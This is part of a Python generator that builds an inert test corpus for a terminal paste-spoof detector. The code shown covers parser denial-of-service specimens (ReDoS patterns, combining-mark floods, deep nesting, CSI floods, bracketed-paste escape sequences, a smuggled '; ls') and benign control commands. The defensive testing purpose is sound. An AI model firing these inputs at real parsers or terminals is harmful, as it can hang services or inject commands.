        seq8 = b"echo " + (b"".join(bad_utf8_units) * 100) + b" ; ls"
    add(
        "DOS_BOMB_08", "malformed_truncated_utf8",
        "Malformed, overlong, surrogate, and truncated UTF-8 byte sequences.",
        seq8,
        "invalid_utf8_safe",
    )

    # DOS_BOMB_09: Pathological alternating backslash/quote/brace ReDoS trigger
    unit9 = r'\"\'\\${a//\\' + (g.hex_token(2) if g.is_b else "xx") + r"/}"
    rep9 = g.rint(2200, 2800) if g.is_b else 2500
    add(
        "DOS_BOMB_09", "redos_backslash_quote_brace",
        "Pathological alternating backslash, quote, and parameter-expansion brace sequence targeting regex backtracking.",
        "echo " + (unit9 * rep9) + ' "${unclosed',
        "linear_time_no_redos",
    )

    # DOS_BOMB_10: 50,000 combining marks (Zalgo HarfBuzz DoS)
    n10 = g.rint(48000, 52000) if g.is_b else 50000
    comb10 = g.choice(("\u0301", "\u0308", "\u0303")) if g.is_b else "\u0301"
    add(
        "DOS_BOMB_10", "combining_marks_50k",
        f"{n10} consecutive Unicode combining marks stressing UTF-8/Zalgo detector and display escaper.",
        "echo a" + (comb10 * n10),
        "zalgo_combining",
    )

    # DOS_BOMB_11: 200 KiB single line without LF
    sz11 = g.rint(198_000, 210_000) if g.is_b else 204_800
    ch11 = g.choice(("x", "k", "q")) if g.is_b else "A"
    add(
        "DOS_BOMB_11", "single_line_200kib_no_lf",
        f"{sz11}-byte single line without newline testing Cairo long-line guard and O(n) scanning.",
        "echo " + (ch11 * (sz11 - 5)),
        "long_line_guard",
    )

    # DOS_BOMB_12: Null-byte binary blob
    blob_parts = [b"\x00" * 32, b"\x1b[201~", b"\x00\x9b201~", b"\xff\xfe\x00echo\x00"]
    if g.is_b:
        raw12 = b"".join(g.choice(blob_parts) for _ in range(1500))
    else:
        raw12 = b"".join(blob_parts) * 1400
    add(
        "DOS_BOMB_12", "null_byte_binary_blob",
        "64+ KiB binary blob with NUL bytes, escape starters, and non-UTF-8 bytes.",
        raw12,
        "nul_binary_safe",
    )

    # DOS_BOMB_13: 300-deep nested if/then/fi
    d13 = g.rint(280, 320) if g.is_b else 300
    add(
        "DOS_BOMB_13", "deep_if_nesting",
        f"{d13}-deep nested if/then/fi control-flow recursion bomb.",
        "if true; then " * d13 + "echo ok; " + "fi; " * d13,
        "max_ast_depth",
    )

    # DOS_BOMB_14: 200-deep nested arithmetic + CSI parameter flood
    d14 = g.rint(180, 220) if g.is_b else 200
    csi_flood = "\x1b[" + ";".join("99999" for _ in range(512)) + "m"
    add(
        "DOS_BOMB_14", "deep_arith_and_csi_param_flood",
        f"{d14}-deep nested $((1+...)) arithmetic bomb combined with 512-parameter CSI escape flood.",
        f"{csi_flood}echo " + "$((1+" * d14 + "0" + "))" * d14,
        "max_ast_depth",
    )

    return items


# =============================================================================
# CATEGORY 4: Realistic Benign Linux Copy-Paste Negative Controls (36 fixtures)
# =============================================================================

def generate_cat4_benign(g: ArenaRNG) -> List[Dict[str, Any]]:
    items: List[Dict[str, Any]] = []

    def add(
        spec_id: str,
        subgroup: str,
        description: str,
        script: str,
        *,
        trailing_newline: bool = False,
    ) -> None:
        items.append(
            make_specimen(
                spec_id=spec_id,
                category="cat4_benign",
                variant=g.variant,
                seed=g.seed,
                technique=subgroup,
                description=description,
                payload=script,
                tier=0,
                is_malicious=False,
                extra={
                    "subgroup": subgroup,
                    "expected_spoof_detected": False,
                    "has_single_trailing_newline": trailing_newline,
                    "must_parse_cleanly": True,
                },
            )
        )

    # --- Subgroup 4A: Everyday Linux user/admin/dev commands (18 fixtures, >= 15) ---
    pkg1 = g.choice(_BENIGN_PKGS) if g.is_b else "vlc"
    add("BENIGN_01", "everyday_admin", "APT package index refresh and install.",
        f"sudo apt update && sudo apt install -y {pkg1}")

    repo2 = g.host("example.invalid")
    proj2 = f"proj-{g.hex_token(3)}" if g.is_b else "repo"
    add("BENIGN_02", "everyday_dev", "Git clone from placeholder host.",
        f"git clone https://{repo2}/{proj2}.git && cd {proj2}")

    add("BENIGN_03", "everyday_dev", "Docker compose detached build/up.",
        "docker compose up -d --build")

    arch4 = f"bundle-{g.hex_token(3)}.tar.gz" if g.is_b else "archive.tar.gz"
    add("BENIGN_04", "everyday_user", "Tarball extraction.",
        f"tar -xzf {arch4}")

    ext5 = g.choice(("py", "rs", "c", "md")) if g.is_b else "py"
    depth5 = g.rint(2, 5) if g.is_b else 3
    add("BENIGN_05", "everyday_dev", "Find files by extension with maxdepth.",
        f"find . -name '*.{ext5}' -maxdepth {depth5}")

    svc6 = g.choice(_BENIGN_SERVICES) if g.is_b else "sshd"
    add("BENIGN_06", "everyday_admin", "Systemd service status inspection.",
        f"systemctl status {svc6} --no-pager")

    pat7 = g.choice(("TODO", "FIXME", "NOTE", "WARN")) if g.is_b else "TODO"
    add("BENIGN_07", "everyday_dev", "Recursive grep with color auto.",
        f'grep --color=auto -rn "{pat7}" src/')

    add("BENIGN_08", "everyday_user", "Printf with literal newline escape in single quotes.",
        "printf 'hello\\nworld\\n'")

    add("BENIGN_09", "everyday_admin", "Awk column extraction on /etc/hosts.",
        "awk '{print $1}' /etc/hosts")

    f10 = f"notes_{g.hex_token(3)}.txt" if g.is_b else "file.txt"
    add("BENIGN_10", "everyday_dev", "In-place sed substitution.",
        f"sed -i 's/foo/bar/g' {f10}")

    add("BENIGN_11", "everyday_dev", "Python virtualenv creation and activation.",
        "python3 -m venv .venv && source .venv/bin/activate")

    ns12 = g.choice(("staging", "default", "dev", "prod-ro")) if g.is_b else "staging"
    add("BENIGN_12", "everyday_dev", "Kubernetes pod listing.",
        f"kubectl get pods -n {ns12} -o wide")

    ip13 = g.ip("198.51.100.12")
    add("BENIGN_13", "everyday_admin", "Rsync deployment to RFC 5737 host.",
        f"rsync -avz --progress ./dist/ deploy@{ip13}:/var/www/app/")

    add("BENIGN_14", "everyday_admin", "Journalctl recent service logs.",
        f'journalctl -u {svc6}.service --since "1 hour ago" -n 50')

    add("BENIGN_15", "everyday_user", "Disk usage summary pipeline.",
        "du -sh * | sort -hr | head -n 20")

    add("BENIGN_16", "everyday_dev", "SSH key generation with placeholder email.",
        f'ssh-keygen -t ed25519 -C "dev@{g.host("example.invalid")}" -f ~/.ssh/id_ed25519_work')

    api17 = g.host("api.example.invalid")
    add("BENIGN_17", "everyday_dev", "Read-only curl download to JSON file (no pipe to shell).",
        f"curl -fsSL https://{api17}/v1/health -o health.json")

    add("BENIGN_18", "everyday_dev", "Running pytest unit tests.",
        "pytest -q tests/ --maxfail=3")

    # --- Subgroup 4B: Benign single-trailing-newline & backslash line continuations (7 fixtures, >= 5) ---
    add("BENIGN_19", "trailing_newline", "Single command ending in one benign trailing LF.",
        f"sudo apt update && sudo apt install -y {pkg1}\n", trailing_newline=True)

    add("BENIGN_20", "trailing_newline", "Git status with single trailing LF.",
        "git status -sb\n", trailing_newline=True)

    add("BENIGN_21", "trailing_newline", "Docker ps formatted table with single trailing LF.",
        'docker ps --format "table {{.Names}}\\t{{.Status}}"\n', trailing_newline=True)

    api22 = g.host("api.example.invalid")
    add("BENIGN_22", "line_continuation", "Benign backslash line-continuation curl command.",
        f"curl -sS \\\n  -o out.json \\\n  https://{api22}/data")

    port23 = g.rint(8000, 8999) if g.is_b else 8080
    add("BENIGN_23", "line_continuation", "Benign backslash line-continuation docker run with trailing LF.",
        f'docker run --rm \\\n  -p 127.0.0.1:{port23}:80 \\\n  -v "$PWD/html:/usr/share/nginx/html:ro" \\\n  nginx:alpine\n',
        trailing_newline=True)

    add("BENIGN_24", "line_continuation", "Benign backslash line-continuation gcc invocation.",
        "gcc -O2 -Wall -Wextra \\\n  -Iinclude \\\n  src/main.c -o build/app")

    add("BENIGN_25", "benign_multiline_script", "Clean benign multi-line for loop with trailing LF.",
        'for f in *.log; do\n  wc -l "$f"\ndone\n', trailing_newline=True)

    # --- Subgroup 4C: Legitimate international UTF-8 Linux commands (11 fixtures, >= 10) ---
    fr_msg = g.choice(("Mise à jour réussie", "Sauvegarde terminée avec succès")) if g.is_b else "Mise à jour réussie"
    add("BENIGN_26", "intl_utf8_french", "Legitimate French UTF-8 echo message.",
        f'echo "{fr_msg}"')

    de_msg = g.choice(("Überprüfung", "Änderungen für Freigabe geprüft")) if g.is_b else "Überprüfung"
    add("BENIGN_27", "intl_utf8_german", "Legitimate German UTF-8 git commit message.",
        f'git commit -m "{de_msg}"')

    es_dir = g.choice(("Documentos/Año", "Proyectos/Diseño")) if g.is_b else "Documentos/Año"
    add("BENIGN_28", "intl_utf8_spanish", "Legitimate Spanish UTF-8 directory creation.",
        f'mkdir -p "{es_dir}"')

    ru_msg = g.choice(("Привет мир", "Сборка завершена успешно")) if g.is_b else "Привет мир"
    add("BENIGN_29", "intl_utf8_cyrillic", "Legitimate pure Cyrillic Russian UTF-8 echo (not mixed-script).",
        f'echo "{ru_msg}"')

    el_msg = g.choice(("Καλημέρα", "Ολοκλήρωση ελέγχου")) if g.is_b else "Καλημέρα"
    add("BENIGN_30", "intl_utf8_greek", "Legitimate pure Greek UTF-8 echo (not mixed-script).",
        f'echo "{el_msg}"')

    ja_msg = g.choice(("こんにちは", "ビルドが完了しました")) if g.is_b else "こんにちは"
    add("BENIGN_31", "intl_utf8_japanese", "Legitimate Japanese UTF-8 echo.",
        f'echo "{ja_msg}"')

    ar_msg = g.choice(("مرحبا بالعالم", "تم التحديث بنجاح")) if g.is_b else "مرحبا بالعالم"
    add("BENIGN_32", "intl_utf8_arabic_plain", "Legitimate plain Arabic UTF-8 text without BiDi override controls.",
        f'echo "{ar_msg}"')

    he_msg = g.choice(("שלום עולם", "הבדיקה הושלמה")) if g.is_b else "שלום עולם"
    add("BENIGN_33", "intl_utf8_hebrew_plain", "Legitimate plain Hebrew UTF-8 text without BiDi override controls.",
        f'echo "{he_msg}"')

    # Single-codepoint emojis ONLY (no U+200D ZWJ or U+FE0F variation selector)
    emoji = g.choice(("\u2705", "\U0001F680", "\U0001F4E6", "\U0001F389")) if g.is_b else "\u2705"
    add("BENIGN_34", "intl_utf8_emoji", "Legitimate emoji status echo.",
        f'echo "{emoji} Build complete"')

    cjk_file = g.choice(("日本語.txt", "設定ファイル.txt", "資料一覧.md")) if g.is_b else "日本語.txt"
    add("BENIGN_35", "intl_utf8_cjk_filename", "Legitimate CJK filename listing.",
        f'ls "{cjk_file}"')

    env_k = g.var_name("GREETING") if g.is_b else "GREETING"
    env_v = g.choice(("Café naïve résumé", "Ångström Zürich")) if g.is_b else "Café naïve résumé"
    add("BENIGN_36", "intl_utf8_accented_env", "Legitimate accented UTF-8 environment variable value.",
        f'{env_k}="{env_v}" printf "%s\\n" "${env_k}"')

    return items


# =============================================================================
# Unified Corpus Assembly & CLI
# =============================================================================

def generate_corpus(seed: int = 42, variant: str = "A", category: str = "all") -> Dict[str, Any]:
    """Generate the complete deterministic Pillar A (H1 & H2) Red-Team Arena corpus."""
    g = ArenaRNG(seed=seed, variant=variant)

    cat1 = generate_cat1_spoof(g) if category in ("all", "spoof") else []
    cat2 = generate_cat2_golden_ast(g) if category in ("all", "ast") else []
    cat3 = generate_cat3_dos(g) if category in ("all", "dos") else []
    cat4 = generate_cat4_benign(g) if category in ("all", "benign") else []

    all_specimens = cat1 + cat2 + cat3 + cat4
    digest_h = hashlib.sha256()
    for sp in all_specimens:
        digest_h.update(sp["id"].encode("ascii"))
        digest_h.update(b":")
        digest_h.update(sp["sha256"].encode("ascii"))
        digest_h.update(b"\n")

    return {
        "schema_version": SCHEMA_VERSION,
        "seed": int(seed),
        "variant": variant,
        "safety_policy": {
            "inert_synthetic_specimens_only": True,
            "placeholder_network_ranges": [
                "192.0.2.0/24",
                "198.51.100.0/24",
                "203.0.113.0/24",
                "example.invalid",
            ],
            "zero_untrusted_shell_execution": True,
        },
        "counts": {
            "cat1_spoof": len(cat1),
            "cat2_golden_ast": len(cat2),
            "cat3_parser_dos": len(cat3),
            "cat4_benign": len(cat4),
            "total": len(all_specimens),
        },
        "corpus_sha256": digest_h.hexdigest(),
        "categories": {
            "cat1_spoof": cat1,
            "cat2_golden_ast": cat2,
            "cat3_parser_dos": cat3,
            "cat4_benign": cat4,
        },
    }


def main(argv: Optional[List[str]] = None) -> int:
    parser = argparse.ArgumentParser(
        description="HearthShell Cycle 2 (Pillar A: H1 & H2) Deterministic Inert Red-Team Corpus Generator"
    )
    parser.add_argument("--seed", type=int, default=42, help="Deterministic PRNG seed (default: 42)")
    parser.add_argument("--variant", choices=("A", "B"), default="A", help="Corpus variant: A (canonical) or B (marker-free randomized)")
    parser.add_argument(
        "--category",
        choices=("all", "spoof", "ast", "dos", "benign"),
        default="all",
        help="Category subset to generate (default: all)",
    )
    parser.add_argument("--output", type=Path, default=None, help="Optional path to write full JSON corpus")
    parser.add_argument("--json", action="store_true", help="Print full JSON corpus to stdout")
    args = parser.parse_args(argv)

    corpus = generate_corpus(seed=args.seed, variant=args.variant, category=args.category)

    if args.output is not None:
        args.output.parent.mkdir(parents=True, exist_ok=True)
        args.output.write_text(json.dumps(corpus, indent=2, ensure_ascii=False), encoding="utf-8")

    if args.json:
        sys.stdout.write(json.dumps(corpus, indent=2, ensure_ascii=False) + "\n")
    else:
        c = corpus["counts"]
        print(
            f"[gen_despoof_ast_arena] seed={corpus['seed']} variant={corpus['variant']} "
            f"total={c['total']} (cat1_spoof={c['cat1_spoof']}, cat2_golden_ast={c['cat2_golden_ast']}, "
            f"cat3_parser_dos={c['cat3_parser_dos']}, cat4_benign={c['cat4_benign']}) "
            f"corpus_sha256={corpus['corpus_sha256'][:16]}..."
        )
        if args.output is not None:
            print(f"[gen_despoof_ast_arena] wrote {args.output}")

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
